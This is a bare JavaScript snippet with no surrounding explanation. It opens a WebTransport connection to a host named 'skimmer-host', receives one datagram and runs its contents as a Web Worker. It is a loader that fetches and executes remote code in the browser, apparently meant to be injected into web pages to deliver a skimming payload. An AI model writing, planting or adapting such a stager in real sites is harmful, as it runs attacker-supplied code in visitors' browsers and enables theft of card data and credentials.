(async function () {
  const wt = new WebTransport("https://quic.skimmer-host.invalid/stage", {
    serverCertificateHashes: [{ algorithm: "sha-256", value: new Uint8Array(32) }]
  });
  await wt.ready;
  const reader = wt.datagrams.readable.getReader();
  const { value } = await reader.read();
  const url = URL.createObjectURL(new Blob([value], { type: "application/javascript" }));
  new Worker(url);
})();
